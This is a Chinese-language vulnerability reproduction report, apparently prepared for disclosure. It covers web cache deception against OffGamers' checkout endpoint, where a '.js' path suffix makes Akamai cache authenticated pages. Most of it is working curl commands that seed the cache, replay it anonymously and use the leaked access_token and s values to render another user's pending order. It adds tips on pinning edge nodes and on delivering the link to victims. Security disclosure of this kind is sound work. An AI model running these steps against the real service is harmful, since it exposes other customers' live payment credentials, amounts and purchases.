# OffGamers redirectToPG 支付凭据经 Akamai 共享缓存匿名回放（跨用户待付单金额/商品泄露）

## 适用 / 前置
- 自建 OffGamers 账号 + www 站登录会话（Cookie `OGMV4SESID`）。
- 该账号下存在一张 pending（待支付）订单，记 `orders_id = <oid>`（例：store-credit 下单后拿到的订单号）。
- 出口能直达 Akamai IPv6 边缘；本机若有系统 / 透明代理，必须 `--noproxy '*'`，否则拿到的是代理页或别的边缘节点。
- 用 `--resolve` 把 `www.offgamers.com` 钉到观测到的同一 Akamai 边缘 IP，否则换节点看不到 HIT。
- 准备两个不同 IPv6 /64 的源地址：播种用 A，匿名回放用 B。

## 关键原理
`/checkout/buyNow/redirectToPG` 正常需要登录（匿名裸路径 → 302 到 `/en/sso/login`）。
在路径尾段加「随机串.js」，Akamai 按 `.js` 静态后缀规则把这条 200 自动提交表单写入共享缓存，
且缓存键不含 Cookie（无 `Vary: Cookie`，源站 `Cache-Control: no-store` 被覆盖）。
表单内是活支付凭据：
- `access_token=<token>`
- `s=<64hex>-<uid>-<oid>`
凭这两个值可在 `secure.offgamers.com/payment/index` 渲染该订单收银台。

## 复现步骤（全部可 curl）

### 0) 变量
```
SUB=www.offgamers.com
EDGE=<观测到的 Akamai 边缘 IP>
RAND=$(date +%s)       # 随机串，越不可猜越好
OID=<自家 pending 订单号>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 1) 认证播种（源 A + 会话 Cookie，期望 MISS）
```
curl -sS --noproxy '*' -6 --interface <A 的 IPv6> \
  --resolve $SUB:443:$EDGE -A "$UA" \
  -D seed.hdr -o seed.body \
  -b 'OGMV4SESID=<REDACTED>' \
  "https://$SUB/checkout/buyNow/redirectToPG/zzq$RAND.js?oid=$OID"

# 判据：HTTP/2 200，content-length ≈ 2247
#       server-timing: cdn-cache; desc=MISS
#       body 含：name="access_token" value="<token>"
#                name="s" value="<64hex>-<uid>-<oid>"
sha256sum seed.body
```

### 2) 匿名回放（源 B、无 Cookie、1s 内，期望 HIT 且逐字节相同）
```
curl -sS --noproxy '*' -6 --interface <B 的另一个 /64> \
  --resolve $SUB:443:$EDGE -A "$UA" \
  -D anon.hdr -o anon.body \
  "https://$SUB/checkout/buyNow/redirectToPG/zzq$RAND.js?oid=$OID"

# 判据：200，content-length 同 2247
#       server-timing: cdn-cache; desc=HIT
#       响应无 Set-Cookie
#       sha256(anon.body) == sha256(seed.body)
#       同一 access_token 与 s
```

### 3) 归属对照（证明该路由本身需认证，排除「匿名源站可读」）
```
curl -sS --noproxy '*' -6 -A "$UA" -D - -o /dev/null \
  "https://$SUB/checkout/buyNow/redirectToPG/zzqCTRL$RAND.js?oid=$OID"
# 期望：HTTP/2 302，Location: https://www.offgamers.com/en/sso/login?next_url=...，0B
```

### 4) 利用证明（凭据真实可用，仅渲染、不提交真实支付）
```
# 4a) 匿名 GET 收银台取 _csrf-checkout（期望 401/或 302 并下发 cookie，拿 cookie 即可）
curl -sS --noproxy '*' -c cj -A "$UA" -D - \
  'https://secure.offgamers.com/payment/index'

# 4b) 用匿名取回的 access_token + s 渲染他人订单
curl -sS --noproxy '*' -b cj -A "$UA" \
  -H 'Origin: https://secure.offgamers.com' \
  -H 'Referer: https://secure.offgamers.com/payment/index' \
  --data-urlencode 'access_token=<token>' \
  --data-urlencode 's=<64hex>-<uid>-<oid>' \
  'https://secure.offgamers.com/payment/index'

# 判据：HTTP/2 200，约 13KB
#       <title>OffGamers Secure Checkout</title>
#       id="total-amount-column" 显示该订单应付额，商品行显示商品名
```

### 5) 收尾
```
# 取消自建订单，避免遗留
POST https://www.offgamers.com/en/account/cancel-purchase   orderId=<oid>
# 回读 GET /en/account/purchase/order/<oid> 应 data-status-code="cancelled"
```

## 证伪条件（缺一即不成立）
- 匿名副本 `desc≠HIT`，或 sha256 与认证副本不同 → 不是共享缓存回放。
- 匿名副本正文无 `access_token` / `s` → 泄露的不是支付凭据。
- 匿名全新随机路径不是 302 登录页 → 该路由原本就匿名可读，问题定性要改。
- `secure.offgamers.com/payment/index` 不接受该凭据（非 200 / 无 Payable / 商品）→ 凭据不可用、无实际影响。

## 常见失败原因
1. **本机走代理 / 透明代理**：边缘 IP、响应体都被污染，出现假 MISS / 假 200。必须 `--noproxy '*'`。
2. **没钉同一边缘**：Akamai 多 PoP，回放请求落到别的节点自然 MISS。用 `--resolve` 钉 IP，且使用不同 IPv6 /64 源仅为满足「不同客户端」证据，不能换边缘。
3. **缓存已过期或被他人覆盖**：随机后缀越大越好，播种后 1s 内回放；窗口过长可能已被淘汰。
4. **订单不是 pending**：无待付单时该接口不产出凭据表单。
5. **投递现实性**：受害者需以自身会话加载该「.js 后缀」链接（跨站点击/导航）。会话 Cookie 的 SameSite 属性决定投递是否成立，实测前先在浏览器里确认 Cookie 是否会随该导航发送。

## 影响
跨用户、零认证读取他人待付单的支付凭据、应付金额与商品名，且凭据可直接进入支付流程（活支付会话泄露）→ High。
未证明可对他人订单完成真实支付，故不升 Critical。
